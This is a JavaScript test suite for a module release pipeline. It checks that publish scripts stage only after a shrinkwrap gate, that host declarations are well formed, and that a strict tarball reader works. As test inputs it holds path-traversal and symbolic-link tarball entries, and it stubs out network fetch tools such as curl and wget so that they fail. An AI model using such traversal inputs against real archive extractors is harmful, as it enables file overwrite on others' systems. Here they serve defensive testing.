  const target = moveProcess(makeProcessCheckout());
  const stagers = [];
  const walk = (folder) => {
    for (const entry of fs.readdirSync(folder, { withFileTypes: true })) {
      if (entry.name === 'node_modules' || entry.name === '.git') continue;
      const at = path.join(folder, entry.name);
      if (entry.isDirectory()) walk(at);
      else if (/\bnpm\s+(stage|publish)\b|\bpnpm\s+(publish|release)\b|\byarn\s+publish\b/.test(codeLines(fs.readFileSync(at, 'utf8')))) stagers.push(path.relative(target, at));
    }
  };
  walk(target);
  assert.deepEqual(stagers, ['scripts/publish-module.sh'], `files that can reach a publish: ${stagers}`);
  assert.equal(JSON.parse(fs.readFileSync(path.join(target, 'package.json'), 'utf8')).scripts.release, 'scripts/publish-module.sh');
  assert.deepEqual(scriptsThatPublish(target), []);

  // Each way a package.json could publish beside the script is found: in an entry, and in a file an entry runs.
  const planted = moveProcess(makeProcessCheckout());
  const manifestAt = path.join(planted, 'modules/procy/package.json');
  const manifest = JSON.parse(fs.readFileSync(manifestAt, 'utf8'));
  Object.assign(manifest.scripts, { a: 'npm publish', b: 'npm run build && npm stage publish x.tgz', c: 'pnpm publish --no-git-checks', d: 'yarn publish', e: 'node ./after.mjs' });
  fs.writeFileSync(manifestAt, JSON.stringify(manifest));
  put(planted, 'modules/procy/after.mjs', "import { execSync } from 'node:child_process';\nexecSync('npm publish');\n");
  const rootAt = path.join(planted, 'package.json');
  const rootManifest = JSON.parse(fs.readFileSync(rootAt, 'utf8'));
  rootManifest.scripts.f = 'bash scripts/ship.sh';
  fs.writeFileSync(rootAt, JSON.stringify(rootManifest));
  put(planted, 'scripts/ship.sh', '#!/bin/sh\n# npm publish is named in a comment only\nnpm stage publish "$1"\n');
  assert.deepEqual(scriptsThatPublish(planted).sort(), [
    'modules/procy/package.json scripts.a: npm publish',
    'modules/procy/package.json scripts.b: npm run build && npm stage publish x.tgz',
    'modules/procy/package.json scripts.c: pnpm publish --no-git-checks',
    'modules/procy/package.json scripts.d: yarn publish',
    'modules/procy/package.json scripts.e runs modules/procy/after.mjs, which publishes',
    'package.json scripts.f runs scripts/ship.sh, which publishes',
  ]);
  const script = fs.readFileSync(path.join(target, 'scripts/publish-module.sh'), 'utf8');
  const code = script.split('\n').filter((line) => !/^\s*#/.test(line)).join('\n');
  const gate = code.search(/install-matches-shrinkwrap\.mjs/);
  const stage = code.search(/npm stage publish/);
  assert.ok(gate > 0 && stage > gate, `the gate (${gate}) comes before npm stage (${stage})`);
  assert.equal([...code.matchAll(/npm stage publish/g)].length, 1, 'one place stages');
  assert.ok(!/npm publish/.test(code), 'nothing runs npm publish');
});

test('gate: the sentence about a version outside a range is judged by the range, and left out when a held version satisfies it or the range cannot be judged', () => {
  const manifest = { name: 'm', version: '1.0.0', dependencies: { top: '^4.0.0' } };
  const list = (...versions) => ({ packages: { '': {}, ...Object.fromEntries(versions.map((version, at) => [at === 0 ? 'node_modules/x' : `node_modules/y${at}/node_modules/x`, { version }])) } });
  const output = 'npm error Missing: x@^4.0.0 from lock file';
  const semver = realSemver();
  const asking = { ...manifest, dependencies: { x: '^4.0.0' } };
  assert.match(outsideRangeCause({ output, shrinkwrap: list('5.0.0'), manifest: asking, semver }), /m@1\.0\.0 asks for x \^4\.0\.0, and the list holds x 5\.0\.0, which is outside that range/);
  assert.equal(outsideRangeCause({ output, shrinkwrap: list('4.5.7'), manifest: asking, semver }), undefined, 'a held version inside the range: npm refused for another reason');
  assert.equal(outsideRangeCause({ output, shrinkwrap: list('5.0.0', '4.1.0'), manifest: asking, semver }), undefined, 'one of two held versions satisfies it');
  assert.equal(outsideRangeCause({ output, shrinkwrap: list('5.0.0'), manifest: asking, semver: undefined }), undefined, 'no semver to judge with: npm\'s message stands alone');
  assert.equal(outsideRangeCause({ output, shrinkwrap: list('5.0.0'), manifest: { ...manifest, dependencies: { x: 'not a range' } }, semver }), undefined);
});

test('gate: the bare install line fails nothing when npm exits cleanly and leaves no record (the line says nothing was measured)', async () => {
  const root = fs.realpathSync(scratch());
  put(root, 'bin/npm', '#!/bin/sh\nexit 0\n');
  fs.chmodSync(path.join(root, 'bin/npm'), 0o755);
  const tarball = path.join(root, 'any.tgz');
  fs.writeFileSync(tarball, 'bytes');
  const before = process.env.PATH;
  process.env.PATH = `${path.join(root, 'bin')}:${before}`;
  try {
    const said = await bareInstallBeside({ tarball, manifest: { name: '@listen-fire/mod', version: '1.0.0' }, upstream: 'http://127.0.0.1:9/', scratch: root });
    assert.match(said, /npm wrote no record of what it installed, so nothing was measured; this fails nothing$/);
  } finally {
    process.env.PATH = before;
  }
});

// ---- the hosts a Node module reaches, from data/node-reaches.json ----

test('node reaches: the data file holds the four process modules, each one of reaches or reachesAnyHost with a reason; a process module with no entry is refused, and the move writes lfNode and one README sentence', () => {
  const table = JSON.parse(fs.readFileSync(path.join(here, 'data/node-reaches.json'), 'utf8'));
  assert.deepEqual(Object.keys(table).sort(), ['document-ai', 'models', 's3-files', 'wake-cloud-tasks']);
  for (const [name, entry] of Object.entries(table)) {
    assert.ok(typeof entry.reason === 'string' && entry.reason.length > 0, name);
    assert.deepEqual(nodeReachesFor(name, { processModule: true, pkg: {} }).block, entry.reachesAnyHost === true ? { reachesAnyHost: true } : { reaches: entry.reaches });
    assert.ok(!/\b(secure|safe|isolated|protected)\b/i.test(entry.reason), `the reason of ${name} says what the code does`);
  }
  assert.equal(table['s3-files'].reason, 'not listed; not examined.');
  assert.equal(nodeReachesFor('foo', { processModule: false, pkg: {}, table: {} }), undefined);
  refusal(() => nodeReachesFor('procy', { processModule: true, pkg: {}, table: {} }), /node-reaches\.json has no entry for procy, a process module/);
  const bad = (entry, pattern) => refusal(() => nodeReachesFor('procy', { processModule: true, pkg: {}, table: { procy: entry } }), pattern);
  bad({ reason: 'r' }, /not exactly one of "reaches"/);
  bad({ reaches: ['a.example'], reachesAnyHost: true, reason: 'r' }, /not exactly one of "reaches"/);
  bad({ reaches: [], reason: 'r' }, /not exactly one of "reaches"/);
  bad({ reachesAnyHost: false, reason: 'r' }, /not exactly one of "reaches"/);
  bad({ reaches: ['a.example'] }, /not exactly one of "reaches"/);
  refusal(() => nodeReachesFor('procy', { processModule: true, pkg: { lfNode: {} }, table: { procy: { reachesAnyHost: true, reason: 'r' } } }), /already has "lfNode"/);

  const said = [];
  const target = moveProcess(makeProcessCheckout(), {}, (line) => said.push(line));
  const written = JSON.parse(fs.readFileSync(path.join(target, 'modules/procy/package.json'), 'utf8'));
  assert.deepEqual(written.lfNode, { reaches: ['api.procy.example'] });
  assert.ok(!('lf' in written), 'the lf block would make the kit read the package as an adapter');
  assert.ok(said.includes('lfNode written into package.json from scripts/module-export/data/node-reaches.json: {"reaches":["api.procy.example"]}, because its source fixes api.procy.example.'), said.join('\n'));
  const readme = fs.readFileSync(path.join(target, 'README.md'), 'utf8');
  assert.ok(readme.includes('The module declares in its `package.json` (`lfNode`) that it reaches these hosts: `api.procy.example`, which is what a reviewer checks against its source, and listen-fire does not limit the hosts a Node module reaches.'), readme);
  const any = moveProcess(makeProcessCheckout(), { nodeReaches: { procy: { reachesAnyHost: true, reason: 'a setting.' } } });
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(any, 'modules/procy/package.json'), 'utf8')).lfNode, { reachesAnyHost: true });
  assert.match(fs.readFileSync(path.join(any, 'README.md'), 'utf8'), /that it reaches any host, which is what a reviewer checks/);
  assert.ok(!/\b(secure|safe|isolated|protected)\b/i.test(nodeReachesSentence({ reachesAnyHost: true })));
  assert.throws(() => moveProcess(makeProcessCheckout(), { nodeReaches: {} }), (error) => error instanceof Refusal && /no entry for procy/.test(error.message));
});

// ---- how a Node module's README says to install it, from data/list-names.json ----

const REAL_SLOTS = { 'wake-cloud-tasks': ['wake'], 'document-ai': ['ocr'], models: ['models', 'ocr'], 's3-files': ['files'] };
const realSection = (name) => {
  const names = listNamesFor(name, { processModule: true, slots: REAL_SLOTS[name] });
  const entries = REAL_SLOTS[name].map((slot) => ({ file: `lf-external.${slot}.yaml`, entry: `${name}_${slot}`.replace(/-/g, '_'), slot }));
  return installSection({ entries, names, reaches: 'REACHES' });
};

test('list names: each of the four modules has the name the owner decided, and the README says the command line for each', () => {
  const table = JSON.parse(fs.readFileSync(path.join(here, 'data/list-names.json'), 'utf8'));
  assert.deepEqual(Object.keys(table).sort(), ['document-ai', 'models', 's3-files', 'wake-cloud-tasks']);
  assert.deepEqual(table['wake-cloud-tasks'].listed, { wake: '@lf/gcp-cloud-tasks' });
  assert.deepEqual(table['document-ai'].listed, { ocr: '@lf/gcp-document-ai' });
  assert.deepEqual(table.models.listed, { models: '@lf/gcp-vertex-ai', ocr: '@lf/gcp-vertex-ai' });
  assert.deepEqual(table['s3-files'].listed, {});
  const commands = (name) => realSection(name).split('\n').filter((line) => line.startsWith('listen-fire add '));
  assert.deepEqual(commands('wake-cloud-tasks'), ['listen-fire add wake=@lf/gcp-cloud-tasks']);
  assert.deepEqual(commands('document-ai'), ['listen-fire add ocr=@lf/gcp-document-ai']);
  assert.deepEqual(commands('models'), ['listen-fire add models=@lf/gcp-vertex-ai', 'listen-fire add ocr=@lf/gcp-vertex-ai']);
  assert.deepEqual(commands('s3-files'), []);
  assert.equal(addCommand({ role: 'wake', listName: '@lf/gcp-cloud-tasks' }), 'listen-fire add wake=@lf/gcp-cloud-tasks');
});

test('list names: a listed module says the warning, the question, what --yes does, what the host does around it, and that a Google module holds its key; s3-files says it is not listed', () => {
  for (const name of ['wake-cloud-tasks', 'document-ai', 'models']) {
    const text = realSection(name);
    assert.match(text, /prints a warning that it is about to install a Node module, and asks before it does\. Answer `y`\. In a script, `--yes` answers the question, and the warning is still printed\. Without `--yes` and without a terminal, `add` refuses\./, name);
    assert.match(text, /- It starts the module as a Node process, as your user\./, name);
    assert.match(text, /- It does not limit what that process reads, writes, starts or reaches\./, name);
    assert.match(text, /- One copy of the module serves every tenant that connects it, so the module is trusted with all of them\./, name);
    assert.match(text, /- The module holds the Google service account key itself when one is given: .* Without one it uses the Google credentials of the environment it runs in\. /, name);
    assert.match(text, /^REACHES$/m, 'the hosts sentence follows');
    assert.ok(!/externals\//.test(text), name);
  }
  const s3 = realSection('s3-files');
  assert.match(s3, /This module is not on the modules list, so `listen-fire add` does not install it\./);
  assert.match(s3, /externals\/s3_files_files\//);
  assert.ok(!/service account key/.test(s3));
  for (const name of Object.keys(REAL_SLOTS)) assert.ok(!/\b(secure|safe|isolated|protected)\b/i.test(realSection(name)), name);
});

test('list names: an entry that does not fit the install entries, or is missing, is refused', () => {
  const ok = { listed: { models: '@lf/a' }, holdsKey: false };
  const bad = (entry, slots, pattern) => refusal(() => listNamesFor('procy', { processModule: true, slots, table: { procy: entry } }), pattern);
  assert.equal(listNamesFor('foo', { processModule: false, slots: [], table: {} }), undefined);
  refusal(() => listNamesFor('procy', { processModule: true, slots: ['models'], table: {} }), /list-names\.json has no entry for procy, a process module/);
  assert.deepEqual(listNamesFor('procy', { processModule: true, slots: ['models'], table: { procy: ok } }), ok);
  bad({ listed: { wake: '@lf/a' }, holdsKey: false }, ['models'], /none of its install entries fills the wake role/);
  bad({ listed: { models: '@lf/a' }, holdsKey: false }, ['models', 'ocr'], /leaves out its ocr install entry/);
  bad({ listed: { models: 'lf/a' }, holdsKey: false }, ['models'], /not @scope\/name/);
  bad({ listed: { models: '@lf/a' } }, ['models'], /not \{ "listed"/);
  bad({ listed: [], holdsKey: false }, ['models'], /not \{ "listed"/);
  assert.deepEqual(listNamesFor('procy', { processModule: true, slots: ['files'], table: { procy: { listed: {}, holdsKey: false } } }), { listed: {}, holdsKey: false });
});

test('the install check says which optional packages of the list npm left out, and fails nothing for them', () => {
  const expected = new Map([
    ['node_modules/a', { version: '1.0.0', integrity: 'i', mayBeAbsent: false, name: 'a' }],
    ['node_modules/fsx', { version: '2.0.0', integrity: 'i', mayBeAbsent: true, name: 'fsx' }],
    ['node_modules/a/node_modules/@s/mac', { version: '3.1.0', integrity: 'i', mayBeAbsent: true, name: '@s/mac' }],
  ]);
  const placed = { 'node_modules/a': { version: '1.0.0', integrity: 'i' }, 'node_modules/fsx': { version: '2.0.0', integrity: 'i' } };
  assert.deepEqual(optionalLeftOut({ placed, expected }), ['@s/mac@3.1.0']);
  assert.deepEqual(optionalLeftOut({ placed: { ...placed, 'node_modules/a/node_modules/@s/mac': { version: '3.1.0' } }, expected }), []);
  assert.deepEqual(differences({ placed, onDisk: new Map([['node_modules/a', { name: 'a', version: '1.0.0' }], ['node_modules/fsx', { name: 'fsx', version: '2.0.0' }]]), expected, whose: 'its list' }), []);
});

test('pack check: a process module\'s package must declare lfNode with exactly one of reaches and reachesAnyHost', () => {
  const run = (lfNode) => {
    const root = packRoot({ shrinkwrap: goodShrinkwrap(), manifest: lfNode === undefined ? { lfNode: undefined } : { lfNode } });
    return packModule(root);
  };
  assert.equal(run({ reaches: ['a.example'] }).status, 0, run({ reaches: ['a.example'] }).stderr);
  assert.equal(run({ reachesAnyHost: true }).status, 0);
  const none = run(undefined);
  assert.equal(none.status, 1);
  assert.match(none.stderr, /package\.json has no "lfNode" block/);
  const both = run({ reaches: ['a.example'], reachesAnyHost: true });
  assert.match(both.stderr, /lfNode must hold exactly one of "reaches" and "reachesAnyHost"; it holds both/);
  assert.match(run({}).stderr, /it holds neither/);
  assert.match(run({ reaches: [] }).stderr, /lfNode\.reaches must be a list of host names \(lower case letters, digits, hyphens and dots, such as api\.example\.com\), at least one/);
  for (const host of ['*', 'https://x', ' a b ', 'A.example', 'a..example', '-a.example']) assert.equal(run({ reaches: [host] }).status, 1, host);
  assert.match(run({ reachesAnyHost: true, note: 'x' }).stderr, /lfNode holds "note", which listen-fire does not read/);
  assert.match(run({ reachesAnyHost: 'yes' }).stderr, /lfNode\.reachesAnyHost must be true/);
});

// ---- npm overrides for one module, from data/npm-overrides.json ----

test('npm overrides: the data file holds one entry per module, each with a reason; the move writes a process module\'s entry into its package.json and says why', () => {
  const table = JSON.parse(fs.readFileSync(path.join(here, 'data/npm-overrides.json'), 'utf8'));
  assert.deepEqual(Object.keys(table), ['models']);
  assert.deepEqual(table.models.overrides, { openai: { zod: '$zod' } });
  assert.ok(npmOverrideFor('models', { processModule: true, pkg: {} }).reason.length > 0);
  assert.match(table.models.reason, /not on the release path/);
  assert.equal(npmOverrideFor('procy', { processModule: true, pkg: {} }), undefined);
  const said = [];
  const target = moveProcess(makeProcessCheckout(), { npmOverrides: { procy: { overrides: { oa: { zz: '$zz' } }, reason: 'oa asks for zz 3 as an optional peer.' } } }, (line) => said.push(line));
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(target, 'modules/procy/package.json'), 'utf8')).overrides, { oa: { zz: '$zz' } });
  assert.ok(said.includes('npm overrides written into package.json from scripts/module-export/data/npm-overrides.json: {"oa":{"zz":"$zz"}}, because oa asks for zz 3 as an optional peer.'), said.join('\n'));
  const none = [];
  assert.ok(!('overrides' in JSON.parse(fs.readFileSync(path.join(moveProcess(makeProcessCheckout(), { npmOverrides: {} }, (line) => none.push(line)), 'modules/procy/package.json'), 'utf8'))));
  assert.ok(none.includes('npm overrides: scripts/module-export/data/npm-overrides.json holds none for procy.'));
  refusal(() => npmOverrideFor('procy', { processModule: true, pkg: {}, table: { procy: { overrides: { a: 'b' } } } }), /gives procy an entry that is not \{ "overrides": \{ \.\.\. \}, "reason": "\.\.\." \}/);
  refusal(() => npmOverrideFor('foo', { processModule: false, pkg: {}, table: { foo: { overrides: { a: 'b' }, reason: 'r' } } }), /foo is not a process module: only a process module carries a list/);
  refusal(() => npmOverrideFor('procy', { processModule: true, pkg: { overrides: {} }, table: { procy: { overrides: { a: 'b' }, reason: 'r' } } }), /already has "overrides"/);
});

test('npm overrides: npm refuses to make the list of a module whose dependency asks for another major of a package it pins, as an optional peer; with the module\'s entry it makes the list of the tested tree, and the install listen-fire does places it', { skip: NO_NPM }, async () => {
  const registry = await loopbackRegistry();
  try {
    for (const manifest of [{ name: 'zz', version: '3.0.0' }, { name: 'zz', version: '4.0.0' }, { name: 'oa', version: '1.0.0', peerDependencies: { zz: '^3.0.0' }, peerDependenciesMeta: { zz: { optional: true } } }]) registry.add(manifest);
    const conflicted = { name: '@listen-fire/mod', version: '1.0.0', main: 'index.js', dependencies: { oa: '1.0.0', zz: '4.0.0' }, engines: MOD.engines, lfNode: MOD.lfNode };
    const refused = await makeList(npmListRoot(conflicted, {}), registry.url);
    assert.equal(refused.status, 1, refused.stdout + refused.stderr);
    assert.match(refused.stderr, /ERESOLVE/);
    assert.match(refused.stderr, /peerOptional zz@"\^3\.0\.0" from oa@1\.0\.0/);
    const entry = { ...conflicted, overrides: { oa: { zz: '$zz' } } };
    const root = npmListRoot(entry, {});
    const made = await makeList(root, registry.url);
    assert.equal(made.status, 0, made.stdout + made.stderr);
    assert.match(made.stdout, /and its own \{"oa":\{"zz":"\$zz"\}\}/);
    const list = JSON.parse(fs.readFileSync(path.join(root, 'modules/mod/npm-shrinkwrap.json'), 'utf8'));
    assert.deepEqual(Object.keys(list.packages).sort(), ['', 'node_modules/oa', 'node_modules/zz']);
    assert.equal(list.packages['node_modules/zz'].version, '4.0.0', 'the tree this repository tested: oa with zz 4');
    const gate = await compareTarball(root, registry.pack(entry, { 'npm-shrinkwrap.json': JSON.stringify(list) }), registry.url);
    assert.equal(gate.status, 0, gate.stdout + gate.stderr);
    // npm reads no overrides of a dependency: a person who installs the package directly gets the list inside it, oa with zz 4.
    assert.match(gate.stdout, /a bare npm install of @listen-fire\/mod@1\.0\.0 .* puts 0 packages beside the package that the list does not hold, at the versions npm picked today; this fails nothing/);
  } finally {
    await registry.close();
  }
});

// ---- a module with a component: the push has a script of its own, and the npm step resolves no listen-fire ----

// A written repository with one module that has a component, modules/comp, and the files its check made: the component, the npm tarball that
// carries it, and their record. Stand ins on PATH record every call: each way to fetch or run fetched code exits 1; npm answers --version and
// stage and fails anything else. The listen-fire stand in (bin-tool/listen-fire, given by LF_PROGRAMS where a test wants one) answers as
// TOOL_MODE says: published, or the version exists with the file TOOL_HELD (the tested file when unset) behind it.
function componentRoot({ npmPackage = true, tarballEntries } = {}) {
  const root = fs.realpathSync(scratch());
  for (const file of ['publish-module.sh', 'push-component.sh', 'program.sh', 'read-module.mjs', 'sha256.mjs', 'install-matches-shrinkwrap.mjs', 'load-semver.mjs']) {
    put(root, `scripts/${file}`, fs.readFileSync(path.join(here, file)));
    fs.chmodSync(path.join(root, 'scripts', file), 0o755);
  }
  put(root, 'scripts/tag-on-default-branch.sh', '#!/bin/sh\nexit 0\n');
  // Stands in for check-module.sh: the files it makes are already in .checked; it records that it ran.
  put(root, 'scripts/check-module.sh', `#!/bin/sh\necho "check-module.sh $*" >> "${root}/calls"\n`);
  for (const file of ['tag-on-default-branch.sh', 'check-module.sh']) fs.chmodSync(path.join(root, 'scripts', file), 0o755);
  put(root, 'programs.json', JSON.stringify({ newest: '0.18.0' }));
  const manifest = { name: '@listen-fire/comp', version: '1.0.0', files: ['dist'], publishTo: 'ghcr.io/acme/comp', lf: { name: '@lf/comp', component: 'dist/comp.wasm', ...(npmPackage ? {} : { role: 'models' }) }, ...(npmPackage ? {} : { private: true }) };
  put(root, 'modules/comp/package.json', JSON.stringify(manifest, null, 2));
  const component = path.join(root, 'modules/comp/dist/comp.wasm');
  put(root, 'modules/comp/dist/comp.wasm', '\0asm the component the check built');
  const sha256 = (file) => execFileSync(process.execPath, [path.join(root, 'scripts/sha256.mjs'), file], { encoding: 'utf8' }).trim();
  const tarball = path.join(root, '.checked/comp.tgz');
  const lines = [`${sha256(component)}  modules/comp/dist/comp.wasm`];
  if (npmPackage) {
    put(root, '.checked/comp.tgz', rawTarball(tarballEntries ?? [{ name: 'package/package.json', body: JSON.stringify(manifest) }, { name: 'package/dist/comp.wasm', body: fs.readFileSync(component, 'utf8') }]));
    lines.push(`${sha256(tarball)}  .checked/comp.tgz`);
  }
  put(root, '.checked/comp.sha256', `${lines.join('\n')}\n`);
  const bin = path.join(root, 'bin');
  for (const name of ['curl', 'wget', 'sh', 'pnpm', 'npx', 'corepack', 'yarn', 'docker', 'oras', 'listen-fire']) put(bin, name, `#!/bin/bash\necho "${name} $*" >> "${root}/calls"\nexit 1\n`);
  put(bin, 'npm', `#!/bin/bash\necho "npm $*" >> "${root}/calls"\ncase "$1" in\n  --version) echo 11.21.3 ;;\n  stage) exit 0 ;;\n  *) exit 1 ;;\nesac\n`);
  const digest = `sha256:${'d'.repeat(64)}`;
  put(root, 'bin-tool/listen-fire', `#!/bin/bash
echo "listen-fire $*" >> "${root}/calls"
case "$1 $2" in
  "--version ") echo "listen-fire 0.18.0" ;;
  "modules publish")
    if [ "$TOOL_MODE" = exists ]; then echo '{"error":"comp 1.0.0 is already published","code":"PUBLISH_VERSION_EXISTS"}'; exit 1; fi
    echo "{\\"address\\":\\"ghcr.io/acme/comp@1.0.0\\",\\"checksum\\":\\"$TOOL_CHECKSUM\\",\\"digest\\":\\"${digest}\\"}" ;;
  "init project") mkdir project ;;
  add*) echo "{\\"modules\\":{\\"@lf/comp\\":{\\"version\\":\\"1.0.0\\",\\"checksum\\":\\"\${TOOL_HELD:-$TOOL_CHECKSUM}\\",\\"digest\\":\\"${digest}\\"}}}" > lf.lock ;;
  *) exit 1 ;;
esac
`);
  for (const dir of [bin, path.join(root, 'bin-tool')]) for (const name of fs.readdirSync(dir)) fs.chmodSync(path.join(dir, name), 0o755);
  const env = Object.fromEntries(Object.entries(process.env).filter(([key]) => !/^(LF_|npm_config_|GITHUB_)/i.test(key) && !/token|auth|password/i.test(key)));
  const run = (script, args, extra = {}) => {
    fs.rmSync(path.join(root, 'calls'), { force: true });
    const ran = spawnSync('/bin/bash', [path.join(root, 'scripts', script), ...args, 'modules/comp'], {
      cwd: root,
      encoding: 'utf8',
      env: { ...env, HOME: root, TMPDIR: root, PATH: `${bin}:${path.dirname(process.execPath)}:/usr/bin:/bin`, GITHUB_REF_NAME: 'comp-v1.0.0', TOOL_CHECKSUM: sha256(component), ...extra },
    });
    const calls = fs.existsSync(path.join(root, 'calls')) ? fs.readFileSync(path.join(root, 'calls'), 'utf8').trim().split('\n') : [];
    return { ...ran, out: `${ran.stdout}${ran.stderr}`, calls };
  };
  const sri = `sha512-${crypto.createHash('sha512').update(npmPackage ? fs.readFileSync(tarball) : '').digest('base64')}`;
  return { root, run, tool: path.join(root, 'bin-tool/listen-fire'), tarball, component, sri, tested: sha256(component), digest };
}

test('publish-module.sh, run as the publish job runs it for a module with a component (--checked --gate-passed, LF_PROGRAMS unset): it pushes nothing, resolves no listen-fire, and calls npm only for its version and the one stage', () => {
  const { root, run, sri, tarball } = componentRoot();
  for (const flags of [['--checked', '--gate-passed', sri], ['--checked', '--npm-only', '--gate-passed', sri]]) {
    const ran = run('publish-module.sh', flags, { GITHUB_ACTIONS: 'true' });
    assert.equal(ran.status, 0, `${flags.join(' ')}: ${ran.out}\ncalls: ${ran.calls.join('\n')}`);
    assert.deepEqual(ran.calls, ['npm --version', `npm stage publish ${tarball} --access public --tag latest --ignore-scripts`], `${flags.join(' ')}: ${ran.out}`);
    assert.ok(!fs.existsSync(path.join(root, '.programs')), 'no listen-fire was installed');
  }
  // The text holds no route to the tool: no program.sh, no program_for, no modules publish.
  const code = fs.readFileSync(path.join(here, 'publish-module.sh'), 'utf8').split('\n').filter((line) => !/^\s*#/.test(line)).join('\n');
  assert.doesNotMatch(code, /program\.sh|program_for|modules publish|\$program\b/);
});

test('push-component.sh: it pushes the tested component with listen-fire and prints the line for the modules list; it calls no npm; a rerun finds the same file in the registry and passes with the same line; another file there stops it; a component that is not the tested one is refused before listen-fire runs', () => {
  const { root, run, tool, tested, digest } = componentRoot();
  const listing = `"1.0.0": "${digest}"`;
  const first = run('push-component.sh', ['--listing-to', path.join(root, 'listing')], { LF_PROGRAMS: tool });
  assert.equal(first.status, 0, first.out);
  assert.deepEqual(first.calls, ['listen-fire modules publish modules/comp --to ghcr.io/acme/comp --json'], first.out);
  assert.ok(first.stdout.includes(`\n${listing}\n`), first.out);
  assert.match(first.stdout, /Until it is listed, a project adds it by its address: listen-fire add ghcr\.io\/acme\/comp@1\.0\.0/);
  assert.equal(fs.readFileSync(path.join(root, 'listing'), 'utf8'), `${listing}\n`);
  // A rerun after a release that pushed the component and then failed on npm.
  const again = run('push-component.sh', [], { LF_PROGRAMS: tool, TOOL_MODE: 'exists' });
  assert.equal(again.status, 0, again.out);
  assert.match(again.out, /the file this run's check tested\. An earlier attempt of this run published it, so this run goes on to npm/);
  assert.ok(again.stdout.includes(`\n${listing}\n`), again.out);
  assert.ok(again.calls.every((call) => call.startsWith('listen-fire ')), `calls: ${again.calls.join('\n')}`);
  const other = run('push-component.sh', [], { LF_PROGRAMS: tool, TOOL_MODE: 'exists', TOOL_HELD: `sha256:${'e'.repeat(64)}` });
  assert.notEqual(other.status, 0, other.out);
  assert.match(other.out, /so the registry's file is another build\. A published version is never replaced, so this run stops/);
  assert.match(other.out, /run the publish workflow by hand from the tag with npm_only checked/);
  // With LF_PROGRAMS unset it resolves the release programs.json names: the installer, fetched by version tag (the curl stand in fails it).
  const unset = run('push-component.sh', []);
  assert.notEqual(unset.status, 0, unset.out);
  assert.deepEqual(unset.calls.map((call) => call.split(' ').slice(0, 3).join(' ')), ['curl -fsSL -o'], unset.out);
  assert.match(unset.calls[0], / https:\/\/raw\.githubusercontent\.com\/listen-fire\/listen-fire\/lf-v0\.18\.0\/scripts\/dist\/install\.sh$/);
  fs.appendFileSync(path.join(root, 'modules/comp/dist/comp.wasm'), 'changed');
  const changed = run('push-component.sh', [], { LF_PROGRAMS: tool });
  assert.notEqual(changed.status, 0, changed.out);
  assert.match(changed.out, new RegExp(`Expected modules/comp/dist/comp\\.wasm to be the file the check tested, ${tested}; found sha256:[0-9a-f]{64}\\. Nothing was pushed\\.`));
  assert.deepEqual(changed.calls, [], 'nothing ran before the refusal');
  // Its text holds no npm command at all.
  assert.doesNotMatch(codeLines(fs.readFileSync(path.join(here, 'push-component.sh'), 'utf8')), /(^\s*|[;&|(]\s*)npm\s/m);
  // A process module has no component to push.
  put(root, 'modules/comp/package.json', JSON.stringify({ name: '@listen-fire/comp', version: '1.0.0' }));
  put(root, 'modules/comp/lf-external.yaml', 'name: comp\n');
  const processModule = run('push-component.sh', [], { LF_PROGRAMS: tool });
  assert.notEqual(processModule.status, 0);
  assert.match(processModule.out, /modules\/comp is a process module, which has none/);
});

test('publish-module.sh by hand for a module with a component: the check, then the push (push-component.sh), then npm, in that order, and the line for the modules list again as its last lines; --npm-only pushes nothing', () => {
  const { run, tool, digest } = componentRoot();
  const ran = run('publish-module.sh', [], { LF_PROGRAMS: tool, LF_SKIP_NPM: '1' });
  assert.equal(ran.status, 0, ran.out);
  assert.deepEqual(ran.calls, ['check-module.sh modules/comp', 'listen-fire modules publish modules/comp --to ghcr.io/acme/comp --json'], ran.out);
  const tail = ran.stdout.trim().split('\n').slice(-2);
  assert.equal(tail[1], `"1.0.0": "${digest}"`, ran.out);
  assert.ok(ran.stdout.indexOf(`"1.0.0": "${digest}"`) < ran.stdout.indexOf('Nothing is staged on npm (LF_SKIP_NPM=1)'), 'the push says the line before npm');
  const npmOnly = run('publish-module.sh', ['--npm-only'], { LF_PROGRAMS: tool, LF_SKIP_NPM: '1' });
  assert.equal(npmOnly.status, 0, npmOnly.out);
  assert.deepEqual(npmOnly.calls, ['check-module.sh modules/comp'], npmOnly.out);
  // A module that fills a role has no npm package: the push alone.
  const role = componentRoot({ npmPackage: false });
  const roleRan = role.run('publish-module.sh', [], { LF_PROGRAMS: role.tool });
  assert.equal(roleRan.status, 0, roleRan.out);
  assert.deepEqual(roleRan.calls, ['check-module.sh modules/comp', 'listen-fire modules publish modules/comp --to ghcr.io/acme/comp --json'], roleRan.out);
  assert.match(roleRan.stdout, /Nothing is staged on npm: modules\/comp\/package\.json gives lf\.role/);
});

test('publish-module.sh --checked, for a module with a component: the tarball is read by the strict reader before its component is compared; a symbolic link entry, a climbing path and a tarball without the component are each refused by name, nothing is unpacked, and nothing is staged', () => {
  const manifest = JSON.stringify({ name: '@listen-fire/comp' });
  const component = '\0asm the component the check built';
  for (const [what, entries, said] of [
    ['a symbolic link entry', [{ name: 'package/package.json', body: manifest }, { name: 'package/dist', type: '2' }, { name: 'package/dist/comp.wasm', body: component }], /Expected \.checked\/comp\.tgz to be a package file listen-fire add reads; it holds "package\/dist", an entry that is neither a file nor a folder \(tar type "2"\)\. Nothing was published\./],
    ['a climbing path', [{ name: 'package/package.json', body: manifest }, { name: 'package/../dist/comp.wasm', body: component }], /holds "package\/\.\.\/dist\/comp\.wasm", a name with an empty, `\.` or `\.\.` part/],
    ['no component', [{ name: 'package/package.json', body: manifest }], /Expected the npm tarball to carry the component the check tested, sha256:[0-9a-f]{64}, as package\/dist\/comp\.wasm; it carries no file\. Nothing was published\./],
    ['another component', [{ name: 'package/package.json', body: manifest }, { name: 'package/dist/comp.wasm', body: 'another build' }], /it carries sha256:[0-9a-f]{64}\. Nothing was published\./],
  ]) {
    const { root, run, sri } = componentRoot({ tarballEntries: entries });
    const ran = run('publish-module.sh', ['--checked', '--gate-passed', sri], { GITHUB_ACTIONS: 'true' });
    assert.notEqual(ran.status, 0, `${what}: ${ran.out}`);
    assert.match(ran.out, said, what);
    assert.deepEqual(ran.calls, [], `${what}: nothing staged`);
    assert.deepEqual(fs.readdirSync(root).filter((entry) => /^lf-modules-publish-/.test(entry)), [], `${what}: the scratch folder is gone`);
    assert.ok(!fs.existsSync(path.join(root, 'dist')) && !fs.existsSync(path.join(root, 'package')), `${what}: nothing unpacked`);
  }
});

// A repository at a commit holding modules/comp, a module with a component, and the files of a packed file that match it; the build output
